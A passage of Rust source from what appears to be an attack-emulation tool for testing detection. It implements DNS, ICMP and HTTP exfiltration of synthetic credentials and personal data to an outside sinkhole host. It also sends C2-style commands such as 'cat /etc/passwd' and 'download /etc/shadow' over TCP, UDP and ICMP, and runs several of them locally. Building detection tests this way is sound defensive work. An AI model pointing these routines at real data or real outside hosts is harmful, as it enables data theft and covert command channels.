    let stderr = String::from_utf8_lossy(&output.stderr);
    let why = stderr.lines().map(str::trim).find(|l| !l.is_empty()).unwrap_or("no packet sent");
    Err(format!("ping exit {}: {}", output.status.code().unwrap_or(-1), head(why, 120)))
}

/// A `protocol` parameter with a mode to run, in lower case; an unknown one
/// is an error before anything is made (it was a success that sent nothing).
fn known_protocol(protocol: &str, modes: [&str; 3]) -> Result<String, String> {
    let protocol = protocol.trim().to_lowercase();
    if modes.contains(&protocol.as_str()) {
        Ok(protocol)
    } else {
        Err(format!("Unsupported protocol '{protocol}' (supported: {})", modes.join(", ")))
    }
}

/// Send each payload over its own TCP connection (val110 net-01: the nc
/// command got `<` and the file name as literal arguments, so not one byte
/// was ever sent, and every spawn counted as a transmission).  Returns per
/// payload Ok(bytes written plus any response) or Err(reason).
pub async fn send_tcp_payloads(
    target: &str,
    port: &str,
    payloads: &[String],
    connect_wait: Duration,
    read_wait: Option<Duration>,
) -> Vec<Result<(usize, Vec<u8>), String>> {
    let mut out = Vec::with_capacity(payloads.len());
    for payload in payloads {
        let addr = format!("{target}:{port}");
        let r = match timeout(connect_wait, TcpStream::connect(&addr)).await {
            Err(_) => Err(format!("connect to {addr} timed out")),
            Ok(Err(e)) => Err(format!("connect to {addr}: {e}")),
            Ok(Ok(mut stream)) => match stream.write_all(payload.as_bytes()).await {
                Err(e) => Err(format!("write: {e}")),
                Ok(()) => {
                    let _ = stream.shutdown().await;
                    let mut resp = Vec::new();
                    if let Some(w) = read_wait {
                        let mut buf = [0u8; 2048];
                        if let Ok(Ok(n)) = timeout(w, stream.read(&mut buf)).await {
                            resp.extend_from_slice(&buf[..n]);
                        }
                    }
                    Ok((payload.len(), resp))
                }
            },
        };
        out.push(r);
    }
    out
}

/// Send each payload as one UDP datagram from a fresh socket (val110 9.3:
/// the UDP mode piped a temp file through nc, so with no nc nothing left,
/// and every spawn counted as a transmission).  Returns per payload
/// Ok(bytes the kernel took, any reply within `read_wait`) or Err(reason):
/// only a datagram handed whole to the kernel counts as sent.
pub async fn send_udp_payloads(
    target: &str,
    port: &str,
    payloads: &[String],
    read_wait: Option<Duration>,
) -> Vec<Result<(usize, Vec<u8>), String>> {
    let addr = match port.parse::<u16>() {
        Err(_) => Err(format!("bad UDP port {port:?}")),
        Ok(p) => match tokio::net::lookup_host((target, p)).await {
            Err(e) => Err(format!("resolve {target}: {e}")),
            Ok(mut addrs) => addrs
                .next()
                .ok_or_else(|| format!("resolve {target}: no address")),
        },
    };
    let mut out = Vec::with_capacity(payloads.len());
    for payload in payloads {
        let r = match &addr {
            Err(e) => Err(e.clone()),
            Ok(addr) => {
                let bind = if addr.is_ipv4() { "0.0.0.0:0" } else { "[::]:0" };
                match UdpSocket::bind(bind).await {
                    Err(e) => Err(format!("UDP socket: {e}")),
                    Ok(sock) => match sock.connect(addr).await {
                        Err(e) => Err(format!("UDP connect {addr}: {e}")),
                        Ok(()) => match sock.send(payload.as_bytes()).await {
                            Err(e) => Err(format!("send to {addr}: {e}")),
                            Ok(n) if n != payload.len() => {
                                Err(format!("send to {addr}: {n} of {} bytes", payload.len()))
                            }
                            Ok(n) => {
                                let mut resp = Vec::new();
                                if let Some(w) = read_wait {
                                    let mut buf = [0u8; 2048];
                                    if let Ok(Ok(got)) = timeout(w, sock.recv(&mut buf)).await {
                                        resp.extend_from_slice(&buf[..got]);
                                    }
                                }
                                Ok((n, resp))
                            }
                        },
                    },
                }
            }
        };
        out.push(r);
    }
    out
}

async fn resolve_sinkhole_ip_t1048() -> String {
    use tokio::net::lookup_host;
    match lookup_host(format!("{}:80", T1048_SINKHOLE_LOOKUP_DOMAIN)).await {
        Ok(mut addrs) => {
            if let Some(addr) = addrs.find(|a| a.is_ipv4()) {
                let ip = addr.ip().to_string();
                debug!(
                    "[T1048] Sinkhole resolved: {} -> {}",
                    T1048_SINKHOLE_LOOKUP_DOMAIN, ip
                );
                return ip;
            }
            warn!(
                "[T1048] Sinkhole lookup returned no IPv4 address - using fallback {}",
                T1048_SAFE_TEST_IP_FALLBACK
            );
            T1048_SAFE_TEST_IP_FALLBACK.to_string()
        }
        Err(e) => {
            warn!(
                "[T1048] Sinkhole lookup failed ({}) - using fallback {}",
                e, T1048_SAFE_TEST_IP_FALLBACK
            );
            T1048_SAFE_TEST_IP_FALLBACK.to_string()
        }
    }
}

pub struct ExfiltrationOverAlternativeProtocol {}

#[async_trait]
impl AttackTechnique for ExfiltrationOverAlternativeProtocol {
    fn info(&self) -> Technique {
        Technique {
            id: "T1048".to_string(),
            name: "Exfiltration Over Alternative Protocol".to_string(),
            description: "Generates telemetry for data exfiltration using alternative protocols like DNS or ICMP".to_string(),
            category: "EXFILTRATION".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "protocol".to_string(),
                    description: "Protocol to use for exfiltration (dns, icmp, http)".to_string(),
                    required: true,
                    default: Some("dns".to_string()),
                },
                TechniqueParameter {
                    name: "data_file".to_string(),
                    description: "Path to save test data to be exfiltrated".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_exfil_data.txt".to_string()),
                },
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save exfiltration log".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_exfil_log.txt".to_string()),
                },
                TechniqueParameter {
                    name: "target".to_string(),
                    description: "Target for exfiltration (domain for DNS, IP for ICMP, URL for HTTP). DNS default uses GoCortex exfil sink (t1048.signalbench.sigre.xyz); override for ICMP or HTTP targets.".to_string(),
                    required: false,
                    default: Some("t1048.signalbench.sigre.xyz".to_string()),
                },
            ],
            detection: "Network monitoring can detect unusual DNS queries, ICMP traffic, or HTTP requests".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let technique_info = self.info();

            // Get parameters from config or use defaults
            let protocol = config
                .parameters
                .get("protocol")
                .unwrap_or(&"dns".to_string())
                .clone();
            let mode = known_protocol(&protocol, ["dns", "icmp", "http"])?;
            const DEFAULT_DATA: &str = "/tmp/signalbench_exfil_data.txt";
            const DEFAULT_LOG: &str = "/tmp/signalbench_exfil_log.txt";
            let requested_data = param(config, "data_file");
            let requested_log = param(config, "log_file");
            let target = config
                .parameters
                .get("target")
                .unwrap_or(&"t1048.signalbench.sigre.xyz".to_string())
                .clone();
            if mode == "http" {
                crate::techniques::refuse_sinkhole_ssh_url(&target).await?;
            }

            if dry_run {
                let data_file = requested_data.unwrap_or_else(|| DEFAULT_DATA.to_string());
                let log_file = requested_log.unwrap_or_else(|| DEFAULT_LOG.to_string());
                let dry_msg = if mode == "dns" {
                    let sinkhole_ip = resolve_sinkhole_ip_t1048().await;
                    format!(
                        "Would exfiltrate via DNS: ~{} queries routed directly to {} (@{}) for target domain {}",
                        T1048_DNS_CHUNK_ESTIMATE, T1048_SINKHOLE_LOOKUP_DOMAIN, sinkhole_ip, target
                    )
                } else {
                    format!(
                        "Would perform data exfiltration using {protocol} protocol to {target} and save logs to {log_file}"
                    )
                };
                return Ok(SimulationResult {
                    technique_id: technique_info.id,
                    success: true,
                    message: dry_msg,
                    artifacts: vec![data_file.clone(), log_file.clone()],
                    cleanup_required: true,
                });
            }

            // Create sample data file: new and owner-only, in a private
            // directory unless a path is named (never one that exists)
            let mut run = RunFiles::new();
            let data_file = run.place(requested_data.as_deref(), DEFAULT_DATA)?;
            let mut file = run.create(&data_file)?;

            // Create test sensitive data for exfiltration telemetry
            writeln!(file, "CONFIDENTIAL - Internal Use Only").unwrap();
            writeln!(file, "User database credentials:").unwrap();
            writeln!(file, "  Database: production_db").unwrap();
            writeln!(file, "  Username: db_admin").unwrap();
            writeln!(file, "  Password: TestPassword1234!").unwrap();
            writeln!(file, "API Keys:").unwrap();
            writeln!(file, "  AWS: AKIA0123456789SAMPLE").unwrap();
            writeln!(file, "  Google: AIzaSyDSIMULATED_KEY_123456789").unwrap();
            writeln!(file, "Employee records:").unwrap();
            let employees = [
                ("Alice Carter", "1982"),
                ("James Patel", "1979"),
                ("Maria Okonkwo", "1991"),
                ("David Nguyen", "1985"),
                ("Sophie Braun", "1975"),
            ];
            for (idx, (name, dob_year)) in employees.iter().enumerate() {
                let emp_num = idx + 1;
                writeln!(
                    file,
                    "  Employee #{emp_num}: {name}, SSN: 123-45-678{emp_num}, DOB: 01/0{emp_num}/{dob_year}"
                )
                .unwrap();
            }

            // Close data file
            drop(file);

            // Create log file
            let (log_file, mut log_file_handle) = run.log(requested_log.as_deref(), DEFAULT_LOG)?;

            // Write header
            writeln!(
                log_file_handle,
                "# SignalBench Exfiltration Over Alternative Protocol"
            )
            .unwrap();
            writeln!(log_file_handle, "# MITRE ATT&CK Technique: T1048").unwrap();
            writeln!(log_file_handle, "# Protocol: {protocol}").unwrap();
            writeln!(log_file_handle, "# Target: {target}").unwrap();
            writeln!(log_file_handle, "# Data file: {data_file}").unwrap();
            writeln!(log_file_handle, "# Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(
                log_file_handle,
                "# --------------------------------------------------------"
            )
            .unwrap();

            // Simulate exfiltration process based on the selected protocol
            // (sent, total, last error), counting only real sends
            let (sent, total, last_error): (usize, usize, Option<String>) = match mode.as_str() {
                "dns" => {
                    writeln!(
                        log_file_handle,
                        "\n## DNS Exfiltration - Actual Network Traffic"
                    )
                    .unwrap();

                    // Resolve sinkhole IP once; every query is routed directly to
                    // the EC2 authoritative server via @<sinkhole_ip> so DNS packets
                    // cross the firewall regardless of the host recursive resolver.
                    let sinkhole_ip = resolve_sinkhole_ip_t1048().await;
                    info!(
                        "[T1048] DNS exfil: routing queries directly to {} (@{})",
                        target, sinkhole_ip
                    );
                    writeln!(log_file_handle, "Sinkhole: {sinkhole_ip}").unwrap();

                    // Read the data file
                    let data = std::fs::read_to_string(&data_file)
                        .map_err(|e| format!("Failed to read data file: {e}"))?;

                    // Split data into chunks (DNS has length limitations)
                    let chunks: Vec<&str> = data.split_whitespace().collect();
                    let total = chunks.len();

                    writeln!(
                        log_file_handle,
                        "Encoding data into URL-safe Base64 labels before exfiltration..."
                    )
                    .unwrap();

                    // Native UDP queries straight to the sinkhole (no dig needed)
                    let server: std::net::SocketAddr = match format!("{sinkhole_ip}:53").parse() {
                        Ok(a) => a,
                        Err(e) => return Err(format!("[T1048] bad sinkhole address {sinkhole_ip}: {e}")),
                    };
                    let results = send_dns_exfil_queries(
                        &chunks,
                        &target,
                        server,
                        Duration::from_millis(1500),
                        Duration::from_millis(100),
                    )
                    .await;
                    let mut successful_exfils = 0usize;
                    let mut queries_resolved = 0usize;
                    let mut last_error: Option<String> = None;
                    for (i, (chunk, q)) in chunks.iter().zip(&results).enumerate() {
                        debug!("[T1048] DNS query {}/{}: {}", i + 1, total, q.qname);
                        writeln!(
                            log_file_handle,
                            "[{}] Exfiltrating chunk: {} -> DNS query: {}",
                            i + 1,
                            chunk,
                            q.qname
                        )
                        .unwrap();
                        match &q.outcome {
                            Ok(answered) => {
                                successful_exfils += 1;
                                if *answered {
                                    queries_resolved += 1;
                                }
                                writeln!(
                                    log_file_handle,
                                    "    Sent to {server} ({})",
                                    if *answered { "answered" } else { "no answer" }
                                )
                                .unwrap();
                            }
                            Err(e) => {
                                last_error = Some(e.clone());
                                writeln!(log_file_handle, "    Failed to send DNS query: {e}")
                                    .unwrap();
                            }
                        }
                    }

                    info!(
                        "[T1048] DNS exfil: {} of {} queries sent to {}, {} answered",
                        successful_exfils, total, sinkhole_ip, queries_resolved
                    );
                    writeln!(
                        log_file_handle,
                        "\nExfiltration complete - {}/{} chunks of data sent via actual DNS queries",
                        successful_exfils,
                        total
                    )
                    .unwrap();
                    (successful_exfils, total, last_error)
                }
                "icmp" => {
                    writeln!(
                        log_file_handle,
                        "\n## ICMP Exfiltration - Actual Network Traffic"
                    )
                    .unwrap();

                    // Read the data file
                    let data = std::fs::read_to_string(&data_file)
                        .map_err(|e| format!("Failed to read data file: {e}"))?;

                    // Split data into chunks
                    let chunks: Vec<&str> = data.lines().collect();

                    writeln!(log_file_handle, "Preparing data for ICMP exfiltration...").unwrap();
                    let mut successful_exfils = 0usize;
                    let mut last_error: Option<String> = None;

                    for (i, chunk) in chunks.iter().enumerate() {
                        // Encode data in hex for ICMP payload
                        let hex_data = hex::encode(chunk.as_bytes());
                        let hex_pattern = if hex_data.len() >= 16 {
                            hex_data[0..16].to_string()
                        } else {
                            hex_data.clone()
                        };

                        writeln!(log_file_handle, "[{}] Exfiltrating: {}", i + 1, chunk).unwrap();

                        // Actually execute ping with payload - this will send real ICMP packets
                        let output = Command::new("ping")
                            .arg("-c")
                            .arg("1")
                            .arg("-W")
                            .arg("1") // 1 second timeout to prevent hangs
                            .arg("-p")
                            .arg(&hex_pattern)
                            .arg(&target)
                            .output()
                            .await;

                        match ping_sent(&output) {
                            Ok(()) => successful_exfils += 1,
                            Err(e) => last_error = Some(e),
                        }
                        match output {
                            Ok(result) => {
                                let status = result.status.code().unwrap_or(-1);
                                let stdout = String::from_utf8_lossy(&result.stdout);
                                let stderr = String::from_utf8_lossy(&result.stderr);

                                writeln!(log_file_handle, "    Status: {status}").unwrap();

                                if !stdout.is_empty() {
                                    let summary = head(&stdout, 200);
                                    writeln!(log_file_handle, "    Response: {summary}").unwrap();
                                }

                                if !stderr.is_empty() {
                                    writeln!(log_file_handle, "    Error: {stderr}").unwrap();
                                }
                            }
                            Err(e) => {
                                writeln!(log_file_handle, "    Failed to execute ICMP packet: {e}")
                                    .unwrap();
                            }
                        }

                        // Add delay between packets to avoid flooding
                        sleep(Duration::from_millis(200)).await;
                    }

                    writeln!(log_file_handle, "\nExfiltration complete - {}/{} chunks of data sent via actual ICMP packets", 
                        successful_exfils, chunks.len()).unwrap();
                    (successful_exfils, chunks.len(), last_error)
                }
                "http" => {
                    writeln!(
                        log_file_handle,
                        "\n## HTTP Exfiltration - Actual Network Traffic"
                    )
                    .unwrap();

                    // Read the data file
                    let data = std::fs::read_to_string(&data_file)
                        .map_err(|e| format!("Failed to read data file: {e}"))?;

                    // Split data into chunks
                    let chunks: Vec<&str> = data.lines().collect();

                    writeln!(log_file_handle, "Preparing data for HTTP exfiltration...").unwrap();
                    let mut successful_exfils = 0usize;
                    let mut last_error: Option<String> = None;

                    for (i, chunk) in chunks.iter().enumerate() {
                        // Encode data for HTTP request
                        let encoded = BASE64.encode(chunk);

                        writeln!(log_file_handle, "[{}] Exfiltrating: {}", i + 1, chunk).unwrap();

                        // Using curl to actually send HTTP request with encoded data
                        // Use a target URL (defaults to example.com if not specified)
                        let url = format!("{target}/exfil?data={encoded}");
                        let output = Command::new("curl")
                            .arg("-s")
                            .arg("-m") // timeout in seconds
                            .arg("5")
                            .arg(&url)
                            .output()
                            .await;

                        match output {
                            Ok(result) => {
                                let status = result.status.code().unwrap_or(-1);
                                let stdout = String::from_utf8_lossy(&result.stdout);
                                let stderr = String::from_utf8_lossy(&result.stderr);

                                writeln!(log_file_handle, "    Status: {status}").unwrap();
                                if status == 0 {
                                    successful_exfils += 1;
                                } else {
                                    last_error = Some(format!("curl exit {status}"));
                                }

                                if !stdout.is_empty() {
                                    let summary = head(&stdout, 200);
                                    writeln!(log_file_handle, "    Response: {summary}").unwrap();
                                }

                                if !stderr.is_empty() {
                                    writeln!(log_file_handle, "    Error: {stderr}").unwrap();
                                }
                            }
                            Err(e) => {
                                writeln!(
                                    log_file_handle,
                                    "    Failed to execute HTTP request: {e}"
                                )
                                .unwrap();
                                last_error = Some(format!("curl: {e}"));
                            }
                        }

                        // Add delay between requests to avoid flooding
                        sleep(Duration::from_millis(150)).await;
                    }

                    writeln!(log_file_handle, "\nExfiltration complete - {}/{} chunks of data sent via actual HTTP requests", 
                        successful_exfils, chunks.len()).unwrap();
                    (successful_exfils, chunks.len(), last_error)
                }
                other => return Err(format!("Unsupported protocol '{other}'")),
            };

            // Close log file
            drop(log_file_handle);

            info!("Exfiltration simulation complete, logs saved to {log_file}");

            let (success, status_message) =
                exfil_outcome(&protocol, sent, total, last_error.as_deref());
            Ok(SimulationResult {
                technique_id: technique_info.id,
                success,
                message: match status_message {
                    Some(m) => format!("{m}. Data file: {data_file}, Logs: {log_file}"),
                    None => format!("Exfiltration over {protocol} simulation completed. Data file: {data_file}, Logs: {log_file}"),
                },
                artifacts: run.finish(),
                cleanup_required: true,
            })
        })
    }

    fn cleanup<'a>(&'a self, artifacts: &'a [String]) -> CleanupFuture<'a> {
        Box::pin(async move { remove_artifacts(artifacts) })
    }
}

// ======================================
// T1095 - Non-Application Layer Protocol
// ======================================

/// The C2 commands sent, and run locally for a realistic response.
fn t1095_commands() -> Vec<&'static str> {
    vec![
        "whoami",
        "hostname",
        "ip addr",
        "cat /etc/passwd",
        "ps aux",
        "ls -la /root",
        // -xdev: stay on the root filesystem (val110 net-06: the walk
        // automounted tracefs under /sys/kernel/debug, and on a server it
        // would descend into NFS and other network mounts)
        "find / -xdev -perm -4000 -type f",
        "download /etc/shadow",
        "keylog start",
        "screenshot",
    ]
}

/// Run one C2 command locally, at most 30 s; the start of what it printed.
async fn t1095_run_locally(cmd: &str) -> Option<String> {
    match Command::new("sh").arg("-c").arg(cmd).limit(Duration::from_secs(30)).output().await {
        Ok(out) => {
            let stdout = String::from_utf8_lossy(&out.stdout);
            (!stdout.is_empty()).then(|| head(&stdout, 200))
        }
        Err(e) => {
            debug!("[T1095] Local execution of '{cmd}': {e}");
            None
        }
    }
}

pub struct NonApplicationLayerProtocol {}

#[async_trait]
impl AttackTechnique for NonApplicationLayerProtocol {
    fn info(&self) -> Technique {
        Technique {
            id: "T1095".to_string(),
            name: "Non-Application Layer Protocol".to_string(),
            description: "Generates telemetry for non-application layer protocol C2 communications".to_string(),
            category: "COMMAND_AND_CONTROL".to_string(),
            parameters: vec![
                TechniqueParameter {
                    name: "protocol".to_string(),
                    description: "Protocol to use for telemetry generation (icmp, tcp, udp)".to_string(),
                    required: true,
                    default: Some("tcp".to_string()),
                },
                TechniqueParameter {
                    name: "target".to_string(),
                    description: "Target IP address. Resolved at runtime from sinkhole.signalbench.sigre.xyz (fallback 198.135.184.22) when not overridden.".to_string(),
                    required: true,
                    default: None,
                },
                TechniqueParameter {
                    name: "port".to_string(),
                    description: "Target port (for TCP/UDP)".to_string(),
                    required: false,
                    default: Some("4444".to_string()),
                },
                TechniqueParameter {
                    name: "log_file".to_string(),
                    description: "Path to save C2 simulation log".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_c2_simulation.txt".to_string()),
                },
                TechniqueParameter {
                    name: "command_file".to_string(),
                    description: "Path to save test C2 commands".to_string(),
                    required: false,
                    default: Some("/tmp/signalbench_c2_commands.txt".to_string()),
                },
            ],
            detection: "Network monitoring can detect unusual protocol usage and non-standard communications".to_string(),
            cleanup_support: true,
            platforms: vec!["Linux".to_string()],
            permissions: vec!["user".to_string()],
            voltron_only: false,
            matrix: Matrix::Enterprise,
        }
    }

    fn execute<'a>(&'a self, config: &'a TechniqueConfig, dry_run: bool) -> ExecuteFuture<'a> {
        Box::pin(async move {
            let technique_info = self.info();

            // Resolve sinkhole at startup for dynamic target selection
            let sinkhole_ip = crate::techniques::resolve_sinkhole_ip().await;

            // Get parameters from config or use defaults
            let protocol = config
                .parameters
                .get("protocol")
                .unwrap_or(&"tcp".to_string())
                .clone();
            let mode = known_protocol(&protocol, ["tcp", "udp", "icmp"])?;
            let target = config
                .parameters
                .get("target")
                .cloned()
                .unwrap_or_else(|| sinkhole_ip.clone());
            // Derive fallback from effective target so explicit target overrides are honoured
            let is_fallback = target == crate::techniques::SINKHOLE_IP_FALLBACK;
            let port = config
                .parameters
                .get("port")
                .unwrap_or(&"4444".to_string())
                .clone();
            if mode != "icmp" {
                let number = port.trim().parse().map_err(|_| format!("port must be 1-65535, not '{port}'"))?;
                crate::techniques::refuse_sinkhole_ssh(&target, number).await?;
            }
            const DEFAULT_LOG: &str = "/tmp/signalbench_c2_simulation.txt";
            const DEFAULT_COMMANDS: &str = "/tmp/signalbench_c2_commands.txt";
            let requested_log = param(config, "log_file");
            let requested_commands = param(config, "command_file");

            if dry_run {
                let log_file = requested_log.unwrap_or_else(|| DEFAULT_LOG.to_string());
                let command_file = requested_commands.unwrap_or_else(|| DEFAULT_COMMANDS.to_string());
                return Ok(SimulationResult {
                    technique_id: technique_info.id,
                    success: true,
                    message: format!("Would perform C2 communications using {protocol} protocol to {target}:{port} (resolved sinkhole.signalbench.sigre.xyz, fallback 198.135.184.22); on fallback, traffic is unidirectional (send-only)"),
                    artifacts: vec![log_file.clone(), command_file.clone()],
                    cleanup_required: true,
                });
            }

            // The command file is written for the record and never read
            // back: the commands run below are the ones in this program (it
            // was re-read from a fixed /tmp path, so another user who owned
            // that file chose what root ran).
            let mut run = RunFiles::new();
            let command_file = run.place(requested_commands.as_deref(), DEFAULT_COMMANDS)?;
            let commands = t1095_commands();
            run.write(&command_file, format!("# Test C2 Commands\n{}\n", commands.join("\n")).as_bytes())?;

            // Create log file: 0600, as it records /etc/passwd and /root
            // listings (val110 net-06)
            let (log_file, mut log_file_handle) = run.log(requested_log.as_deref(), DEFAULT_LOG)?;

            // Write header
            writeln!(
                log_file_handle,
                "# SignalBench Non-Application Layer Protocol C2"
            )
            .unwrap();
            writeln!(log_file_handle, "# MITRE ATT&CK Technique: T1095").unwrap();
            writeln!(log_file_handle, "# Protocol: {protocol}").unwrap();
            writeln!(log_file_handle, "# Target: {target}:{port}").unwrap();
            writeln!(log_file_handle, "# Command file: {command_file}").unwrap();
            writeln!(log_file_handle, "# Timestamp: {}", chrono::Local::now()).unwrap();
            writeln!(
                log_file_handle,
                "# --------------------------------------------------------"
            )
            .unwrap();

            let command_lines = commands;

            // Simulate C2 communication based on protocol
            // (protocol, sent, total, last error), counting only real sends
            let (proto, sent, total, last_error): (&str, usize, usize, Option<String>) = match mode.as_str() {
                "tcp" => {
                    writeln!(
                        log_file_handle,
                        "\n## TCP-based C2 - Actual Network Traffic"
                    )
                    .unwrap();
                    writeln!(
                        log_file_handle,
                        "Establishing TCP connection to {target}:{port}..."
                    )
                    .unwrap();

                    // First check if port is actually open (skipped in fallback mode)
                    if !is_fallback {
                        let is_port_open = matches!(
                            timeout(
                                Duration::from_secs(1),
                                TcpStream::connect(format!("{target}:{port}"))
                            )
                            .await,
                            Ok(Ok(_))
                        );
                        if is_port_open {
                            writeln!(log_file_handle, "Target port is open and accessible.")
                                .unwrap();
                        } else {
                            writeln!(log_file_handle, "Target port is closed or not accessible. Will attempt to send data anyway.").unwrap();
                        }
                    }

                    let mut successful_commands = 0usize;
                    let mut last_error: Option<String> = None;

                    // Send each encoded command over its own TCP connection,
                    // natively (no nc needed)
                    writeln!(
                        log_file_handle,
                        "\nExecuting actual command transmission over TCP:"
                    )
                    .unwrap();

                    for (i, cmd) in command_lines.iter().enumerate() {
                        if interrupted() {
                            break;
                        }
                        // Encode command in base64 for transmission
                        let encoded_cmd = BASE64.encode(cmd);

                        writeln!(log_file_handle, "[{}] Sending command: {}", i + 1, cmd).unwrap();
                        writeln!(
                            log_file_handle,
                            "    TX: {} bytes - {}",
                            cmd.len(),
                            encoded_cmd
                        )
                        .unwrap();

                        // On the send-only fallback, do not wait for a reply.
                        let (connect_wait, read_wait) = if is_fallback {
                            (Duration::from_secs(1), None)
                        } else {
                            (Duration::from_secs(3), Some(Duration::from_secs(2)))
                        };
                        let sent = send_tcp_payloads(
                            &target,
                            &port,
                            std::slice::from_ref(&encoded_cmd),
                            connect_wait,
                            read_wait,
                        )
                        .await
                        .pop()
                        .unwrap_or_else(|| Err("no send attempted".to_string()));
                        match sent {
                            Ok((n, resp)) => {
                                successful_commands += 1;
                                writeln!(log_file_handle, "    Sent {n} bytes").unwrap();
                                if !resp.is_empty() {
                                    writeln!(
                                        log_file_handle,
                                        "    Response: {}",
                                        String::from_utf8_lossy(&resp)
                                    )
                                    .unwrap();
                                }
                            }
                            Err(e) => {
                                writeln!(log_file_handle, "    TCP transmission failed: {e}")
                                    .unwrap();
                                last_error = Some(e);
                            }
                        }

                        if !is_fallback {
                            // Also execute the command locally to get a realistic
                            // response (bounded: never longer than 30 s)
                            if let Some(preview) = t1095_run_locally(cmd).await {
                                writeln!(log_file_handle, "    Local execution result: {preview}")
                                    .unwrap();
                            }
                        }

                        // Add delay between commands
                        sleep(Duration::from_millis(300)).await;
                    }

                    writeln!(
                        log_file_handle,
                        "\nC2 communication complete - {}/{} commands transmitted via actual TCP",
                        successful_commands,
                        command_lines.len()
                    )
                    .unwrap();
                    ("TCP", successful_commands, command_lines.len(), last_error)
                }
                "udp" => {
                    writeln!(
                        log_file_handle,
                        "\n## UDP-based C2 - Actual Network Traffic"
                    )
                    .unwrap();

                    writeln!(
                        log_file_handle,
                        "Preparing UDP packets for C2 communication with {target}:{port}..."
                    )
                    .unwrap();
                    let mut successful_commands = 0usize;
                    let mut last_error: Option<String> = None;

                    for (i, cmd) in command_lines.iter().enumerate() {
                        if interrupted() {
                            break;
                        }
                        // Encode command in base64 for transmission
                        let encoded_cmd = BASE64.encode(cmd);

                        writeln!(
                            log_file_handle,
                            "[{}] Sending command via UDP: {}",
                            i + 1,
                            cmd
                        )
                        .unwrap();
                        writeln!(
                            log_file_handle,
                            "    TX UDP Packet: {} bytes - {}",
                            cmd.len(),
                            encoded_cmd
                        )
                        .unwrap();

                        // One datagram, sent natively (no nc, no temp file);
                        // on the send-only fallback no reply is awaited.
                        let read_wait = (!is_fallback).then(|| Duration::from_secs(1));
                        let sent = send_udp_payloads(
                            &target,
                            &port,
                            std::slice::from_ref(&encoded_cmd),
                            read_wait,
                        )
                        .await
                        .pop()
                        .unwrap_or_else(|| Err("no send attempted".to_string()));
                        match sent {
                            Ok((n, resp)) => {
                                successful_commands += 1;
                                writeln!(log_file_handle, "    Sent {n} bytes").unwrap();
                                if !resp.is_empty() {
                                    writeln!(
                                        log_file_handle,
                                        "    Response: {}",
                                        String::from_utf8_lossy(&resp)
                                    )
                                    .unwrap();
                                }
                            }
                            Err(e) => {
                                writeln!(log_file_handle, "    UDP transmission failed: {e}")
                                    .unwrap();
                                last_error = Some(e);
                            }
                        }

                        if !is_fallback {
                            // Also execute the command locally to get a realistic
                            // response (bounded: never longer than 30 s)
                            if let Some(preview) = t1095_run_locally(cmd).await {
                                writeln!(log_file_handle, "    Local execution result: {preview}")
                                    .unwrap();
                            }
                        }

                        // Add delay between packets to avoid flooding
                        sleep(Duration::from_millis(200)).await;
                    }

                    writeln!(
                        log_file_handle,
                        "\nC2 communication complete - {}/{} commands transmitted via actual UDP packets",
                        successful_commands,
                        command_lines.len()
                    )
                    .unwrap();
                    ("UDP", successful_commands, command_lines.len(), last_error)
                }
                "icmp" => {
                    writeln!(
                        log_file_handle,
                        "\n## ICMP-based C2 - Actual Network Traffic"
                    )
                    .unwrap();

                    writeln!(
                        log_file_handle,
                        "Sending ICMP packets for C2 communication with {target}..."
                    )
                    .unwrap();
                    let mut successful_commands = 0usize;
                    let mut last_error: Option<String> = None;

                    for (i, cmd) in command_lines.iter().enumerate() {
                        if interrupted() {
                            break;
                        }
                        // Encode command in hex for ICMP data section
                        let hex_cmd = hex::encode(cmd.as_bytes());
                        let trunc_hex = if hex_cmd.len() > 32 {
                            // ICMP pattern is 16 bytes (32 hex characters) max
                            hex_cmd[0..32].to_string()
                        } else {
                            // Pad with zeros if needed
                            format!("{hex_cmd:0<32}")
                        };

                        writeln!(
                            log_file_handle,
                            "[{}] Sending command via ICMP: {}",
                            i + 1,
                            cmd
                        )
                        .unwrap();
                        writeln!(
                            log_file_handle,
                            "    TX ICMP Packet: {} bytes - pattern 0x{}",
                            cmd.len(),
                            trunc_hex
                        )
                        .unwrap();

                        // Actually send ICMP ping with data pattern
                        let output = Command::new("ping")
                            .arg("-c")
                            .arg("1") // Send 1 packet
                            .arg("-W")
                            .arg("1") // 1 second timeout to prevent hangs
                            .arg("-p") // Pattern to fill packet
                            .arg(&trunc_hex)
                            .arg(&target)
                            .output()
                            .await;

                        match ping_sent(&output) {
                            Ok(()) => successful_commands += 1,
                            Err(e) => last_error = Some(e),
                        }
                        match output {
                            Ok(result) => {
                                if is_fallback {
                                    // Fire-and-forget: packet sent, no response parsing
                                    debug!("[T1095] ping has run (fallback mode)");
                                } else {
                                    let exit_status = result.status.code().unwrap_or(-1);
                                    let stdout = String::from_utf8_lossy(&result.stdout);
                                    let stderr = String::from_utf8_lossy(&result.stderr);

                                    writeln!(
                                        log_file_handle,
                                        "    Command Status: {exit_status}"
                                    )
                                    .unwrap();

                                    if !stdout.is_empty() {
                                        let summary = head(&stdout, 200);
                                        writeln!(log_file_handle, "    Response: {summary}")
                                            .unwrap();
                                    }

                                    if !stderr.is_empty() {
                                        writeln!(log_file_handle, "    Error: {stderr}").unwrap();
                                    }

                                    // Also execute the command locally to get a realistic response
                                    if let Some(preview) = t1095_run_locally(cmd).await {
                                        writeln!(
                                            log_file_handle,
                                            "    Local execution result: {preview}"
                                        )
                                        .unwrap();
                                    }
                                }
                            }
                            Err(e) => {
                                if is_fallback {
                                    debug!("[T1095] ICMP send failed: {e}");
                                } else {
                                    writeln!(log_file_handle, "    ICMP transmission failed: {e}")
                                        .unwrap();
                                }
                            }
                        }

                        // Add delay between packets to avoid flooding
                        sleep(Duration::from_millis(300)).await;
                    }

                    writeln!(log_file_handle, "\nC2 communication complete - {}/{} commands transmitted via actual ICMP packets", 
                        successful_commands, command_lines.len()).unwrap();
                    ("ICMP", successful_commands, command_lines.len(), last_error)
                }
                other => return Err(format!("Unsupported protocol '{other}'")),
            };

